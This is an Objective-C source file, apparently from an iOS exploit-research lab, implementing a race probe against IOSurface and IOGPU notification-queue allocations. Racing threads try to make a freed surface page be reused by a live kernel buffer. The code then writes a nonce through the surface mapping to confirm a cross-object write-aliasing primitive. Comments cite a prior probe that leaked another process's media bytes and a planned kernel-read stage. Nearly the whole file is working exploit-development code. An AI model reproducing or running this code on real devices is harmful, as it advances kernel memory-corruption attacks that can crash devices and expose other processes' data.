//
//  P197NqRebindRace.m — NQ groom + surface race: the controlled-rebind hunt (note 296 §68).
//
//  Pieces (all device-proven separately):
//   - p194: a fetched surface whose pages were recycled shows the PREVIOUS
//     tenant's content (cross-process media bytes captured; forensic sidecar).
//   - p195: IOGPU sel-14 (N,E) scalars allocate EXACT ONE-16K-PAGE kernel
//     buffers with a userland RW mapping (dataQueueMem) — ABI confirmed on
//     24C65 and 23H30.
//
//  THIS PROBE combines them: race surface create/free churn (R2) against
//  BOTH a fetch racer (R1, p194's shape) and an NQ churn thread (R3) that
//  continuously allocates exact-page NQ buffers filled with a UNIQUE NQ
//  marker, holds them ~200 ms, then closes its connection to free them —
//  so kernel-side marker pages continuously compete for freed surface
//  pages. THE RECEIPT WE WANT: a captured divergent read whose content is
//  the NQ MARKER (0xC197...) — the surface's mapping then aliases a LIVE
//  NQ data queue. Confirmation: write a nonce through the captured
//  surface mapping and find it by scanning the R3-held NQ maps — TWO
//  userland mappings of ONE physical page, both addresses logged = the
//  cross-object aliasing receipt (the write-aliasing primitive shape).
//
//  PANIC-POSSIBLE (decommitted-page reads, the known death class). One
//  tap per force-quit. SELF-ARMING: kill switch Documents/p197_noarm.txt
//  reverts to the manual arm law (then p197_arm.txt required).
//  hasKread stays NO (kread32 gate).
//

#import "P197NqRebindRace.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach/mach_init.h>
#import <mach-o/dyld.h>
#import <pthread.h>
#import <setjmp.h>
#import <signal.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <time.h>
#import <unistd.h>

#define P197_BUILD   @"p197-nq-rebind-v1"
#define P197_SECONDS 12
#define P197_RACERS  4
#define P197_NQ_BATCH 8

typedef mach_port_t io_service_t;
typedef mach_port_t io_connect_t;

static sigjmp_buf p197_jmp;
static __thread sigjmp_buf p197_tjmp;
static __thread volatile int p197_tin = 0;
static void p197_fault(int sig) {
    if (p197_tin) { p197_tin = 0; siglongjmp(p197_tjmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p197_guards(void) {
    signal(SIGTRAP, p197_fault); signal(SIGSEGV, p197_fault);
    signal(SIGBUS, p197_fault);  signal(SIGILL, p197_fault);
}
static int p197_rq(volatile uint64_t *p, uint64_t *out) {
    if (sigsetjmp(p197_tjmp, 1) == 0) { p197_tin = 1; *out = *p; p197_tin = 0; return 0; }
    p197_tin = 0; return 1;
}

typedef void *(*p197_cr_t)(CFDictionaryRef);
typedef uint32_t (*p197_gi_t)(void *);
typedef void *(*p197_lk_t)(uint32_t);
typedef void *(*p197_bs_t)(void *);
typedef kern_return_t (*p197_ioopen_t)(io_service_t, task_t, uint32_t, io_connect_t *);
typedef kern_return_t (*p197_call_t)(io_connect_t, uint32_t, const uint64_t *, uint32_t,
                                    void *, size_t, void *, uint32_t *, void *, size_t *);
typedef CFDictionaryRef (*p197_match_t)(const char *);
typedef io_service_t (*p197_getsvc_t)(mach_port_t, CFDictionaryRef);
typedef kern_return_t (*p197_objrel_t)(io_service_t);
typedef kern_return_t (*p197_ioclose_t)(io_connect_t);

static p197_cr_t    p197_sfCreate;
static p197_gi_t    p197_sfGetID;
static p197_lk_t    p197_sfLookup;
static p197_bs_t    p197_sfBase;
static p197_match_t p197_match;
static p197_getsvc_t p197_getsvc;
static p197_objrel_t p197_objrel;
static p197_ioclose_t p197_ioclose;
static p197_ioopen_t p197_ioopen;
static p197_call_t  p197_call;
static mach_port_t *p197_mainPort;

#define P197_NQ_MARK_BASE 0xC197000000000000ull
#define P197_SURF_MARK(k) (0xC194000000000000ull | (uint64_t)(k) | ((uint64_t)(k) << 24))
#define P197_NONCE        0x5EEDBEEF5EEDBEEFull
#define P197_SEL_NQ_CREATE 14

struct p197_shared {
    atomic_bool stop;
    atomic_uint hot_sid;
    atomic_ulong lookups, nulls, intact;
    void *held;                 /* captured divergent surface (ref held) */
    uint32_t zsid; void *zbase;
    uint64_t dump[8];
    /* R3's live NQ maps for the alias scan (producer-consumer, small) */
    atomic_int nqCount;
    uint64_t nqMaps[64];
    atomic_ullong nqSeq;
};

static CFDictionaryRef p197_dict(void) {
    int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4;
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

static void *p197_r1(void *u) {
    struct p197_shared *s = (struct p197_shared *)u;
    while (!atomic_load(&s->stop)) {
        uint32_t sid = atomic_load(&s->hot_sid);
        if (!sid) { atomic_fetch_add(&s->nulls, 1); continue; }
        void *f = p197_sfLookup(sid);
        if (!f) { atomic_fetch_add(&s->nulls, 1); continue; }
        atomic_fetch_add(&s->lookups, 1);
        void *fb = p197_sfBase(f);
        uint64_t q0 = 0;
        if (!fb || p197_rq((volatile uint64_t *)fb, &q0) != 0) { CFRelease(f); continue; }
        if (q0 == P197_SURF_MARK(sid)) { atomic_fetch_add(&s->intact, 1); CFRelease(f); continue; }
        volatile uint64_t *w = (volatile uint64_t *)fb;
        for (int k = 0; k < 8; k++) s->dump[k] = w[k];
        s->zsid = sid; s->zbase = fb; s->held = f;
        atomic_store(&s->stop, true);
        return NULL;
    }
    return NULL;
}

static void *p197_r2(void *u) {
    struct p197_shared *s = (struct p197_shared *)u;
    CFDictionaryRef d = p197_dict();
    uint64_t k = 0;
    while (!atomic_load(&s->stop)) {
        void *v = p197_sfCreate(d);
        if (!v) continue;
        uint32_t sid = p197_sfGetID(v);
        void *b = p197_sfBase(v);
        if (b) { volatile uint64_t *w = (volatile uint64_t *)b;
                 uint64_t m = P197_SURF_MARK(k & 0xffffff); k++;
                 for (int i = 0; i < 8; i++) w[i] = m; }
        if (sid) atomic_store(&s->hot_sid, sid);
        CFRelease(v);
    }
    if (d) CFRelease(d);
    return NULL;
}

static void *p197_r3(void *u) {
    /* the NQ churn: batches of exact-page kernel allocations, marker-filled,
       held ~200 ms, freed by closing the connection — continuous competition
       for the freed surface pages. Each batch's maps publish to s->nqMaps. */
    struct p197_shared *s = (struct p197_shared *)u;
    while (!atomic_load(&s->stop)) {
        io_service_t svc = p197_getsvc ? p197_getsvc(*p197_mainPort, p197_match("IOGPU")) : 0;
        io_connect_t uc = 0;
        if (!svc || p197_ioopen(svc, mach_task_self_, 1, &uc) != 0 || !uc) {
            if (svc) p197_objrel(svc);
            usleep(20000);
            continue;
        }
        p197_objrel(svc);
        uint64_t maps[P197_NQ_BATCH];
        int got = 0;
        for (int i = 0; i < P197_NQ_BATCH; i++) {
            uint64_t in[2] = { 0x1fd, 0x1c };
            struct { uint64_t mem; uint32_t id; uint32_t pad; } out;
            size_t osz = sizeof out;
            memset(&out, 0, sizeof out);
            if (p197_call(uc, P197_SEL_NQ_CREATE, in, 2, NULL, 0, NULL, NULL, &out, &osz) != 0)
                break;
            if (!out.mem) break;
            maps[got++] = out.mem;
        }
        if (got > 0) {
            uint64_t seq = atomic_fetch_add(&s->nqSeq, 1);
            /* marker at +0x100 (clear of the IODataQueue header), unique per batch */
            for (int i = 0; i < got; i++) {
                volatile uint64_t *w = (volatile uint64_t *)(uintptr_t)maps[i];
                w[0x100 / 8] = P197_NQ_MARK_BASE | (uint64_t)(seq & 0xffff) | ((uint64_t)i << 16);
            }
            int base = atomic_load(&s->nqCount);
            if (base + got <= 64) {
                for (int i = 0; i < got; i++) s->nqMaps[base + i] = maps[i];
                atomic_store(&s->nqCount, base + got);
            }
            usleep(200000);   /* hold: the marker pages are LIVE kernel allocations */
        }
        p197_ioclose(uc);     /* frees the batch — back into the pool */
        atomic_store(&s->nqCount, 0);   /* simple reset: maps are stale after close */
    }
    return NULL;
}

@implementation P197NqRebindRace

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p197_nq_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };
    p197_guards();

    L([NSString stringWithFormat:@"=== p197 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P197_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"NQ REBIND RACE: surface churn (R2) + fetch racer (R1) + NQ exact-page churn (R3). "
      @"RECEIPT = a captured read showing the NQ marker (0xC197) => the surface mapping "
      @"aliases a LIVE NQ data queue; then a nonce write + NQ-map scan proves two "
      @"mappings of one page. PANIC-POSSIBLE (decommitted-page deaths). One tap per force-quit.");
    if ([[NSFileManager defaultManager] fileExistsAtPath:
            [docs stringByAppendingPathComponent:@"p197_noarm.txt"]]) {
        if (![[NSFileManager defaultManager] fileExistsAtPath:
                [docs stringByAppendingPathComponent:@"p197_arm.txt"]]) {
            L(@"[arm] kill switch present, no p197_arm.txt — MANUAL ARM LAW. Create it and re-tap.");
            if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
            return log;
        }
    }
    L(@"[arm] SELF-ARMED (kill switch absent).");

    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    void *surf = RTLD_DEFAULT;
    p197_sfCreate = (p197_cr_t)dlsym(surf, "IOSurfaceCreate");
    p197_sfGetID  = (p197_gi_t)dlsym(surf, "IOSurfaceGetID");
    p197_sfLookup = (p197_lk_t)dlsym(surf, "IOSurfaceLookup");
    p197_sfBase   = (p197_bs_t)dlsym(surf, "IOSurfaceGetBaseAddress");
    p197_match    = (p197_match_t)dlsym(iokit, "IOServiceMatching");
    p197_getsvc   = (p197_getsvc_t)dlsym(iokit, "IOServiceGetMatchingService");
    p197_objrel   = (p197_objrel_t)dlsym(iokit, "IOObjectRelease");
    p197_ioclose  = (p197_ioclose_t)dlsym(iokit, "IOServiceClose");
    p197_ioopen   = (p197_ioopen_t)dlsym(iokit, "IOServiceOpen");
    p197_call     = (p197_call_t)dlsym(iokit, "IOConnectCallMethod");
    p197_mainPort = (mach_port_t *)dlsym(iokit, "kIOMainPortDefault");
    if (!p197_mainPort) p197_mainPort = (mach_port_t *)dlsym(iokit, "kIOMasterPortDefault");
    if (!p197_sfCreate || !p197_sfLookup || !p197_sfBase || !p197_match || !p197_call || !p197_mainPort) {
        L(@"STOP: symbol resolution failed");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    struct p197_shared *sh = calloc(1, sizeof *sh);
    atomic_store(&sh->stop, false);
    pthread_t r1[P197_RACERS], r2, r3;
    pthread_attr_t ra, ca;
    pthread_attr_init(&ra);
    pthread_attr_set_qos_class_np(&ra, QOS_CLASS_UTILITY, 0);
    pthread_attr_init(&ca);
    pthread_attr_set_qos_class_np(&ca, QOS_CLASS_USER_INITIATED, 0);
    for (int i = 0; i < P197_RACERS; i++) pthread_create(&r1[i], &ra, p197_r1, sh);
    pthread_create(&r2, &ca, p197_r2, sh);
    pthread_create(&r3, &ca, p197_r3, sh);
    time_t deadline = time(NULL) + P197_SECONDS;
    while (time(NULL) < deadline && !atomic_load(&sh->stop)) usleep(20000);
    atomic_store(&sh->stop, true);
    for (int i = 0; i < P197_RACERS; i++) pthread_join(r1[i], NULL);
    pthread_join(r2, NULL);
    pthread_join(r3, NULL);

    L([NSString stringWithFormat:@"racer: lookups=%llu nulls=%llu intact=%llu captured=%s",
       (unsigned long long)atomic_load(&sh->lookups),
       (unsigned long long)atomic_load(&sh->nulls),
       (unsigned long long)atomic_load(&sh->intact),
       sh->held ? "YES" : "no"]);
    L([NSString stringWithFormat:@"nq churn: batches=%llu",
       (unsigned long long)atomic_load(&sh->nqSeq)]);

    if (!sh->held) {
        L(@"no divergent capture this tap — honest negative; re-tap re-rolls.");
        L(@"hasKread=NO. Panic = receipt (.ips FIRST).");
        free(sh);
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }
    {
        void *f = sh->held; uint32_t sid = sh->zsid; void *fb = sh->zbase;
        uint64_t dump[8]; memcpy(dump, sh->dump, sizeof dump);
        int nqLive = atomic_load(&sh->nqCount);
        uint64_t nqCopy[64]; memcpy(nqCopy, sh->nqMaps, sizeof(uint64_t) * (nqLive > 0 ? nqLive : 0));
        free(sh);
        L([NSString stringWithFormat:@"capture sid=%u base=%p — divergent content:", sid, fb]);
        for (int k = 0; k < 8; k++) {
            uint64_t q = dump[k];
            L([NSString stringWithFormat:@"  +0x%02x 0x%016llx %@", k * 8,
               (unsigned long long)q,
               (q >> 48) == 0xC197 ? @"   <-- NQ MARKER — REBIND RECEIPT CANDIDATE" :
               (q >> 48) == 0xC194 ? @"   <-- our surface-family magic" :
               q == 0 ? @"   <-- zero (fill gap)" : @"   <-- foreign/unlabeled"]);
        }
        int nqHit = 0;
        for (int k = 0; k < 8; k++) if ((dump[k] >> 48) == 0xC197) { nqHit = 1; break; }
        if (nqHit) {
            /* THE ALIAS CONFIRMATION: nonce write through the SURFACE mapping,
               then scan the live NQ maps for it — two mappings, one page. */
            L(@"*** REBIND RECEIPT: the surface read shows an NQ data-queue marker — "
              @"the mapping aliases a LIVE kernel-side NQ allocation. ***");
            volatile uint64_t *w = (volatile uint64_t *)((uint8_t *)fb + 0x100);
            *w = P197_NONCE;
            __sync_synchronize();
            int found = -1;
            for (int i = 0; i < nqLive; i++) {
                volatile uint64_t *nq = (volatile uint64_t *)(uintptr_t)nqCopy[i];
                uint64_t q = 0;
                if (p197_rq(nq + 0x100 / 8, &q) == 0 && q == P197_NONCE) { found = i; break; }
            }
            if (found >= 0) {
                L([NSString stringWithFormat:@"  ALIAS CONFIRMED: nonce written through surface base %p "
                  @"appears at NQ map 0x%llx — TWO userland mappings of ONE physical page. "
                  @"The write-aliasing primitive is demonstrated (write through either, "
                  @"read through the other).", fb, (unsigned long long)nqCopy[found]]);
            } else {
                L([NSString stringWithFormat:@"  nonce not found in the %d live NQ maps (the aliased "
                  @"NQ may have been freed in the churn window) — the marker read alone is "
                  @"still the rebind receipt; re-tap for the full confirmation.", nqLive]);
            }
        } else {
            L(@"capture did not show the NQ marker this tap (foreign/zero content — the "
              @"p194 receipt classes). Re-tap; the NQ churn raises the rebind odds.");
        }
        CFRelease(f);
    }
    L(@"hasKread=NO. Panic = receipt (.ips FIRST). One tap per force-quit.");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
